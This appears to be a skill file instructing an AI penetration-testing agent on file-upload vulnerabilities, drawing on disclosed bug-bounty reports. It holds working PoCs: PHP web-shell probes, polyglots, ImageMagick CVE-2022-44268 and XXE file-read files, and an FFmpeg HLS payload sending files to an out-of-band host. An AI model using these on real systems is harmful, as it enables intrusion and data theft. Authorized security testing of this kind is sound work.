---
name: insecure-file-uploads
description: File upload security testing covering extension bypass, content-type manipulation, and path traversal
---

# Insecure File Uploads

Upload surfaces are high risk: server-side execution (RCE), stored XSS, malware distribution, storage takeover, and DoS. Modern stacks mix direct-to-cloud uploads, background processors, and CDNs—authorization and validation must hold across every step.

## Attack Surface

- Web/mobile/API uploads, direct-to-cloud (S3/GCS/Azure) presigned flows, resumable/multipart protocols (tus, S3 MPU)
- Image/document/media pipelines (ImageMagick/GraphicsMagick, Ghostscript, ExifTool, PDF engines, office converters)
- Admin/bulk importers, archive uploads (zip/tar), report/template uploads, rich text with attachments
- Serving paths: app directly, object storage, CDN, email attachments, previews/thumbnails

## Reconnaissance

### Surface Map

- Endpoints/fields: upload, file, avatar, image, attachment, import, media, document, template
- Direct-to-cloud params: key, bucket, acl, Content-Type, Content-Disposition, x-amz-meta-*, cache-control
- Resumable APIs: create/init → upload/chunk → complete/finalize; check if metadata/headers can be altered late
- Background processors: thumbnails, PDF→image, virus scan queues; identify timing and status transitions

### Capability Probes

- Small probe files of each claimed type; diff resulting Content-Type, Content-Disposition, and X-Content-Type-Options on download
- Magic bytes vs extension: JPEG/GIF/PNG headers; mismatches reveal reliance on extension or MIME sniffing
- SVG/HTML probe: do they render inline (text/html or image/svg+xml) or download (attachment)?
- Archive probe: simple zip with nested path traversal entries and symlinks to detect extraction rules

## Detection Channels

### Server Execution

- Web shell execution (language dependent), config/handler uploads (.htaccess, .user.ini, web.config) enabling execution
- Interpreter-side template/script evaluation during conversion (ImageMagick/Ghostscript/ExifTool)

### Client Execution

- Stored XSS via SVG/HTML/JS if served inline without correct headers; PDF JavaScript; office macros in previewers

### Header and Render

- Missing X-Content-Type-Options: nosniff enabling browser sniff to script
- Content-Type reflection from upload vs server-set; Content-Disposition: inline vs attachment

### Process Side Effects

- AV/CDR race or absence; background job status allows access before scan completes; password-protected archives bypass scanning

## Core Payloads

### Web Shells and Configs

- PHP: GIF polyglot (starts with GIF89a) followed by `<?php echo 1; ?>`; place where PHP is executed
- .htaccess to map extensions to code (AddType/AddHandler); .user.ini (auto_prepend/append_file) for PHP-FPM
- ASP/JSP equivalents where supported; IIS web.config to enable script execution

### Stored XSS

- SVG with onload/onerror handlers served as image/svg+xml or text/html
- HTML file with script when served as text/html or sniffed due to missing nosniff

### MIME Magic Polyglots

- Double extensions: avatar.jpg.php, report.pdf.html; mixed casing: .pHp, .PhAr
- Magic-byte spoofing: valid JPEG header then embedded script; verify server uses content inspection, not extensions alone
- Detector/consumer differential: make the upload validator and the later parser disagree about type, structure, or validity
- Probe detector scan windows, recursion/nesting limits, maximum bytes inspected, invalid-syntax recovery, and version-specific magic databases

### Archive Attacks

- Zip Slip: entries with `../../` to escape extraction dir; symlink-in-zip pointing outside target; nested zips
- Zip bomb: extreme compression ratios to exhaust resources in processors

### Toolchain Exploits

- ImageMagick/GraphicsMagick legacy vectors (policy.xml may mitigate): crafted SVG/PS/EPS invoking external commands or reading files
- Ghostscript in PDF/PS with file operators (%pipe%)
- ExifTool metadata parsing bugs; overly large or crafted EXIF/IPTC/XMP fields

### Cloud Storage Vectors

- S3/GCS presigned uploads: attacker controls Content-Type/Disposition; set text/html or image/svg+xml and inline rendering
- Public-read ACL or permissive bucket policies expose uploads broadly
- Object key injection via user-controlled path prefixes
- Signed URL reuse and stale URLs; serving directly from bucket without attachment + nosniff headers

## Advanced Techniques

### Resumable Multipart

- Change metadata between init and complete (e.g., swap Content-Type/Disposition at finalize)
- Upload benign chunks, then swap last chunk or complete with different source

### Filename and Path

- Unicode homoglyphs, trailing dots/spaces, device names, reserved characters to bypass validators
- Null-byte truncation on legacy stacks; overlong paths; case-insensitive collisions overwriting existing files

### Processing Races

- Request file immediately after upload but before AV/CDR completes
- Trigger heavy conversions (large images, deep PDFs) to widen race windows

### Metadata Abuse

- Oversized EXIF/XMP/IPTC blocks to trigger parser flaws
- Payloads in document properties of Office/PDF rendered by previewers

### Header Manipulation

- Force inline rendering with Content-Type + inline Content-Disposition
- Cache poisoning via CDN with keys missing Vary on Content-Type/Disposition

## Bypass Techniques

### Validation Gaps

- Client-side only checks; relying on JS/MIME provided by browser
- Trusting multipart boundary part headers blindly
- Extension allowlists without server-side content inspection
- One parser validates metadata or leading bytes while another parser processes the full file
- Type-detection wrappers assumed identical even when they bundle different library/database versions

### Evasion Tricks

- Double extensions, mixed case, hidden dotfiles, extra dots (file..png), long paths with allowed suffix
- Multipart name vs filename vs path discrepancies; duplicate parameters and late parameter precedence

## Special Contexts

### Rich Text Editors

- RTEs allow image/attachment uploads and embed links; verify sanitization and serving headers

### Mobile Clients

- Mobile SDKs may send nonstandard MIME or metadata; servers sometimes trust client-side transformations

### Serverless and CDN

- Direct-to-bucket uploads with Lambda/Workers post-processing; verify security decisions are not delegated to frontends
- CDN caching of uploaded content; ensure correct cache keys and headers

## Testing Methodology

1. **Map the pipeline** - Client → ingress → storage → processors → serving. Note where validation and auth occur
2. **Identify allowed types** - Size limits, filename rules, storage keys, and who serves the content
3. **Collect baselines** - Capture resulting URLs and headers for legitimate uploads
4. **Map validators and consumers** - Identify the detector/library/version when possible and every later parser, converter, renderer, or browser context
5. **Exercise bypass families** - Extension games, MIME/content-type, magic bytes, parser limits, polyglots, metadata payloads, archive structure
6. **Validate execution** - Prove the accepted object reaches a more privileged consumer and can execute or render active content


## False Positives

- Upload stored but never served back; or always served as attachment with strict nosniff
- Converters run in locked-down sandboxes with no external IO and no script engines
- AV/CDR blocks the payload and quarantines; access before scan is impossible by design


## Pro Tips

1. Keep PoCs minimal: tiny SVG/HTML for XSS, a single-line PHP/ASP where relevant
2. Always capture download response headers and final MIME; that decides browser behavior
3. Prefer transforming risky formats to safe renderings (SVG→PNG) rather than complex sanitization
4. In presigned flows, constrain all headers and object keys server-side
5. For archives, extract in a chroot/jail with explicit allowlist; drop symlinks and reject traversal
6. Test finalize/complete steps in resumable flows; many validations only run on init
7. Verify background processors with EICAR and tiny polyglots
8. When you cannot get execution, aim for stored XSS or header-driven script execution
9. Validate that CDNs honor attachment/nosniff
10. Document full pipeline behavior per asset type
11. Reproduce detector/consumer mismatches on the deployed library versions; OS packages and language bindings may ship different limits

## Probe → signal

Upload once with a benign marker file to learn where files land and how they are
served (path, domain, `Content-Type`, `Content-Disposition`), then escalate.

| Probe | Vulnerable signal |
|---|---|
| Server-side execution: `shell.php` (`<?php echo "BAZ-".(6*7);`), `.phtml .php5 .phar`, `.jsp`, `.aspx`, `.ashx`, `.cfm` | fetching it returns `BAZ-42` — code execution (remove it after proof) |
| Extension/type mismatches: `x.php.jpg`, `x.jpg.php`, `x.php%00.jpg`, `x.PhP`, trailing dot/space, `x.php::$DATA` (IIS) | executable extension stored despite validation |
| Config upload: `.htaccess` (`AddType application/x-httpd-php .jpg`), `web.config` | subsequent image executes |
| Stored XSS via served files: `.html`, `.svg` (`<svg onload=...>`), `.xml`, `.pdf` with JS, served inline on the **main** origin | script runs in the target's origin |
| Content sniffing: no `X-Content-Type-Options: nosniff`, polyglot GIF/HTML | browser renders as HTML |
| Path control: filename `../../x`, `..%2f`, absolute path, overwriting existing files (`avatar.png` of another user) | write outside the upload dir / overwrite others' files |
| Archive extraction: ZIP with `../` entries (zip slip), symlinks | files written/read outside target dir |
| Parsers: ImageMagick (`.mvg`, PNG text chunk CVE-2022-44268), ExifTool (DjVu CVE-2021-22204), ffmpeg HLS (`.m3u8` with `file://`), Ghostscript (EPS/PDF), XXE via SVG/DOCX/XLSX | file read / RCE / SSRF from the processor |
| Storage: direct-to-S3 uploads with client-chosen key/ACL/content-type | overwrite others' objects, public-read, HTML on the bucket domain |
| Size/count limits | DoS — only with permission |

Payload files: `/usr/share/seclists/Payloads/` (File-Names, Zip-Traversal, Images) and `/usr/share/seclists/Web-Shells/`.

### Crafting test files (no ImageMagick or ExifTool in the sandbox — plain Python)

```python
import struct, zlib
def chunk(t, d): return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
idat = zlib.compress(b"\x00\xff\x00\x00")
# ImageMagick CVE-2022-44268: a resize/convert embeds the named file in the output PNG
leak = chunk(b"tEXt", b"profile\x00/etc/hostname")
open("/workspace/pocs/im-leak.png", "wb").write(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + leak + chunk(b"IDAT", idat) + chunk(b"IEND", b""))
# GIF/PHP polyglot: passes magic-byte checks, executes only where .php is interpreted
open("/workspace/pocs/poly.php.gif", "wb").write(b"GIF89a;\n<?php echo 'BAZ-'.(6*7); ?>")
open("/workspace/pocs/x.svg", "w").write('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>')
```

Read the CVE-2022-44268 result back: download the processed image (thumbnail,
resized avatar), then print every text chunk — a `Raw profile type` chunk whose
hex decodes to the hostname is the file read:

```python
import struct, zlib, sys
b = open(sys.argv[1], "rb").read(); i = 8
while i < len(b):
    n, t = struct.unpack(">I4s", b[i:i+8]); d = b[i+8:i+8+n]; i += 12 + n
    if t == b"zTXt": k, _, z = d.partition(b"\x00"); print(k, zlib.decompress(z[1:])[:300])
    elif t == b"tEXt": print(d[:300])
```

Zip slip: `zipfile.ZipFile("/workspace/pocs/slip.zip","w").writestr("../../baz-slip.txt","BAZ")`,
then look for `baz-slip.txt` where the app would serve it; never target real
files.

## Real-world patterns

`search_disclosed_reports(query="upload <type>", vuln_class="file_upload")`, also `query="imagemagick"`, `query="svg xss"`:

- GitLab #827052 — arbitrary file read via the UploadsRewriter ($20,000); #1439593 — file read via bulk-import uploads ($29,000).
- Semrush #403417 — RCE through logo upload.
- Starbucks #506646 — webshell via file upload.
- Flickr #487008 — arbitrary file read via the ffmpeg HLS parser.
- CS Money #1010466 — blind XSS via image upload.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Parsers chosen by content.** Metadata strippers and converters (ExifTool, ImageMagick) detect the format from bytes, so a renamed file reaches a dangerous parser (ExifTool DjVu → $20k RCE).
- **Outdated converters leak memory.** SVG/image converters with uninitialised-memory bugs return fragments of other requests (keys, cookies) in the rendered image.
- **Allowlist bypass via XML features.** SVG sanitisers that stop enforcing their element allowlist when the file contains entities.
- **Markup files.** Uploaded or committed documents rendered by markup libraries with unsafe options (see `rce`).

## Proof standard (Baz)

- Upload request + the follow-up fetch showing execution/rendering, with the marker. Delete the shell and show the 404 afterwards (`exploitation/post_exploitation`).
- For XSS: the file URL opened in the browser tool on the target origin, with the alert/marker and `document.domain`, plus the served `Content-Type`/`Content-Disposition`/`nosniff` headers that allowed it.
- For a bypassed filter, the rejected baseline upload next to the accepted variant.

## Triage reality

- Rejected: HTML/SVG served from a sandbox domain (`*.usercontent.*`) or as attachment, uploads of "dangerous" files that are never executed or rendered, EXIF data not stripped (usually low).
- Paid: RCE, stored XSS on the main origin, overwriting others' files, file read via parsers.
## Tells from disclosed reports
- **The processor, not the storage, is the bug.** PostScript to Ghostscript, DjVu to ExifTool, HLS to FFmpeg, SVG to an XML parser, PDF and Office to converters.
- **Name-based filters fall to** a trailing space (`shell.aspx `, Starbucks webshell), case, double extension, `;.jpg`, null byte.
- **XML-family uploads** (SVG, DOCX/XLSX/PPTX, XMP in JPEG) give XXE (OX Powerpoint, Informatica JPEG XMP, Zivver SVG).
- **Where the file is served matters:** same origin means stored XSS (HTML, SVG), a separate sandbox domain means it's usually low.
- **Filenames are inputs:** reflected into staff views (blind XSS) and into paths (traversal).
- **Validators that look at only part of the file.** phpBB's content check scanned the first 256 bytes, so padding before the payload passed, and its blocklist missed SVG `onload` and SMIL `animate onbegin` (#3606773). Pad, then place the payload late; try SVG event handlers that are not on the usual blocklist.
- **Server decides type from the extension or an odd extension.** Twitter served an unknown extension (`.test`) with no Content-Type, so the browser sniffed HTML (XSS, #84601); an uploaded AppCache manifest made it persistent. nodeBB took the MIME from the filename (`.html` with HTML in EXIF); booth.pm accepted `Content-Type: text/html; image/png` and served text/html; Dust's API took JSON `contentType: text/html` with `fileName: x.png` (stored XSS to admin takeover); TikTok accepted any extension once the multipart Content-Type was changed. Edit the part Content-Type, API JSON type fields and extension independently.
- **Same-origin script upload defeats CSP.** Rocket.Chat: upload a `.js` file, then `<iframe srcdoc="<script src=/file-upload/ID/x.js>">` runs under `script-src 'self'`. Any upload endpoint serving attacker bytes on the app origin is a CSP bypass even if HTML is blocked. Also Uber's pypi mirror served `.tar.gz` as octet-stream, which IE sniffed to HTML ($750); Concrete5 allowed SVG containing `<html><script>`.
- **SVG sanitizer skipped by a comment or entity.** Shopify's SVG nav-icon whitelist was bypassed with `<svg><!--?php "--><script>..</script>?&gt;</svg>` ($3k), a PHP-looking comment confusing the parser. Probe sanitizers with PI/comment/CDATA/entity/DOCTYPE wrappers around a normal payload.
- **Signed cloud uploads do not sign everything.** Rails ActiveStorage direct upload: content-length was not signed (size limit bypass); `response-content-type`/`response-content-disposition` on GCS/Disk/proxy URLs and a `?disposition=inline` param let the attacker flip a download into inline `text/html` (#407319, $500). Basecamp's GCS bucket similarly allowed dropping `response-content-disposition` and setting `response-content-type=text/html`, then AppCache plus cookie bombing hijacked the bucket. Shopify's POST policy `starts-with $key files/` allowed overwriting other shops' objects ($2k). Always try overriding response-* query params and keys inside the policy prefix.
- **Filename and key collisions overwrite others.** GitLab import archive entries `uploads/<secret>/<name>` overwrote other users' uploads (#534794); Rocket.Chat `ufsImportURL` with another user's `userId` replaced their avatar; Unikrn S3 key `test../../../../test.jpg` escaped the user prefix; Nextcloud theming `key` param controlled the stored filename. Check any param that names the target slot (userId, key, id, type).
- **Mass-assigned URL fields turn uploads into SSRF/file read.** CarrierWave `remote_<field>_url` in an imported `project.json` (`remote_attachment_url`) gave SSRF ($10k #826361); GitLab workhorse multipart field name `[package]` plus query `package.path=/tmp/x` read allowed local paths ($10k #850447); GitLab issue "Move to" copied design uploads past the reporter permission check. Look for a second route that handles the same file without the same check.
- **Extension-forced decoders miss one code path.** Discourse `convert_heif!` accepted a `.heic` whose bytes started `%!PS-Adobe`, ImageMagick dispatched on magic bytes to Ghostscript, and the rendered JPG embedded `/tmp` files including other users' upload temp files (#3738834). Semrush logo upload `test.jpg` that is really PostScript with `%pipe%` gave RCE (824 upvotes); ImageTragick MVG saved as `x.gif`: `image over 0,0 0,0 'https://127.0.0.1/x.php?x=`cmd``. ownCloud preview with ImageMagick MSL (`<read filename=uploaded.jpg/><comment><?php ...?></comment><write filename=/var/www/owncloud/x.php>`) wrote a PHP shell via a thumbnail; try `msl:`/`mvg:` pseudo-protocols and renamed content on every converter.
- **Server-side image parsers leak memory.** librsvg uninitialized memory via an SVG avatar returned AWS keys in the rendered PNG (Basecamp, $8.9k); an ImageMagick GIF disclosure worked under other extensions (HackerOne, $500). Upload a tiny SVG/GIF avatar and inspect the rendered pixels or bytes for noise.
- **Webroot execution through a side door.** Starbucks: `.shtml` upload read `web.config` through SSI, and `shell.asp ` with a trailing space executed (#506646). DoD: a null byte between `asp` and `png` gave RCE. A SCORM zip containing an aspx file listed in `imsmanifest.xml` was extracted into the webroot (DoD). Drupal IMCE and Concrete CMS accepted a PHP payload under `.gif`. Nextcloud with the data directory inside the webroot served uploaded `.php` from `/data/<user>/files/`. DNN `DNNConnect.CKE/Browser/FileUploader.ashx` (CVE-2025-64095) allowed unauthenticated upload and overwrite. Look in package/course/theme importers, not only avatar fields.
- **Metadata becomes markup later.** A filename or WordPress `sub_sizes[].file` reaching a `src` attribute gave stored XSS in wp-admin (#3931771); a unicode filename char made a WordPress attachment page render as HTML; Roundcube `display-attachment` served HTML inline (needs cookie tossing from a sibling subdomain). Put payloads in filename and metadata fields, then view them in the admin surface.
- **Upload plus a JDBC/driver or file write chains to RCE.** Aiven #1547877 ($5k): the SQLite JDBC driver wrote an attacker-chosen db file with an embedded JAR as a BLOB; SSRF to localhost Jolokia then called DiagnosticCommand `jvmtiAgentLoad` on it. If you can make a service write a file with attacker bytes anywhere readable, ask which loader (JVM agent, plugin dir, `.so`, cron) will pick it up.
- **Backup/restore and import features read files.** Discourse backup restore tar symlink, GitLab import `file` path overwriting `authorized_keys` ($2k #298873), Weblate XLF upload XXE, Informatica JPEG XMP XXE (Java UA). Archive restore paths are admin-only but often reachable by a low role through import.
- **Quota and policy bypasses are cheap but small.** LINE negative file size bypassed the quota ($500); Slack snippet filetype mislabeled an exe as csv ($1.5k); Phabricator private-file transformations became public ($1k, Mozilla); DoD accepted a modified file to defeat signature AV. Report these only when they are the clear impact, and do not expect more than low-to-medium pay.
- **Client-side tools that upload.** Uploaded filenames or `accept` attributes can themselves carry traversal into clients (see `path_traversal_lfi_rfi`).

## Ready-to-build proof files (harmless reads only)
Upload each under an *allowed* extension, then look wherever the processed result appears (thumbnail, preview, converted file, metadata, error text). Read only harmless files such as `/etc/hostname` or `/etc/passwd`; never secrets beyond the proof.

**FFmpeg HLS local file read** (video uploads, thumbnails). Save as `poc.avi` or `poc.mp4`; FFmpeg detects HLS by content:
```
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
concat:file:///etc/hostname|subfile,,start,0,end,64,,:http://<oob-domain>/x
#EXT-X-ENDLIST
```
The simpler variant has the line `file:///etc/passwd` after `#EXTINF`. The file content shows up as text in the generated thumbnail or in an OOB request.

**ImageMagick PNG text-chunk file read** (CVE-2022-44268, resize or convert pipelines):
```bash
python3 - <<'PY'
import zlib, struct
def chunk(t, d): return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xffffffff)
ihdr = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
idat = zlib.compress(b"\x00\xff\x00\x00")
png = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"tEXt", b"profile\x00/etc/hostname") + chunk(b"IDAT", idat) + chunk(b"IEND", b"")
open("poc.png", "wb").write(png)
PY
```
Download the processed image and read the hex in its `Raw profile type` text chunk (`identify -verbose out.png`).

**Ghostscript fingerprint** (PostScript/EPS renamed to `.jpg`/`.pdf`). This only renders the version string, harmless:
```
%!PS
/Courier findfont 20 scalefont setfont 10 10 moveto (GS:) show product show ( ) show revision 20 string cvs show showpage
```
If the rendered image shows a Ghostscript version, look up its known sandbox-escape CVEs before going further.

**SVG XXE and SSRF** (avatar, logo and icon uploads processed server-side):
```xml
<?xml version="1.0"?><!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="400" height="60"><text x="5" y="40">&x;</text></svg>
```
For SSRF, use `<image href="http://<oob-domain>/svg"/>`. If the server-side renderer has no fonts, the text may render as boxes; count them, or use the OOB variant.

**Office files (XLSX/DOCX/PPTX) XXE:** unzip a real file, add a DOCTYPE with an external entity to `[Content_Types].xml` or `xl/workbook.xml` that references `http://<oob-domain>/x`, then re-zip it (`zip -r poc.xlsx .`). An OOB hit proves the XML parser resolves entities.

**Archive symlink read** (import, theme, plugin, backup restore):
```bash
ln -s /etc/hostname link.txt
tar -czf poc.tar.gz link.txt        # tar stores the symlink itself by default
zip --symlinks poc.zip link.txt     # zip needs --symlinks to keep it
```
If the imported content shows the hostname, the extractor follows symlinks.

**Zip-slip write probe:** an entry named `../../../../tmp/zz_<marker>.txt`. Prove it only with a harmless marker file in a temp path, and never overwrite anything.

**HTML-to-PDF renderers** (invoices, reports, exports with user HTML): `<iframe src="file:///etc/hostname" width=800 height=200></iframe>`, `<img src="http://<oob-domain>/pdf">`, and `<link rel=attachment href="file:///etc/hostname">` for PDF attachments (wkhtmltopdf and WeasyPrint differ). Check the User-Agent of the OOB request to fingerprint the renderer.
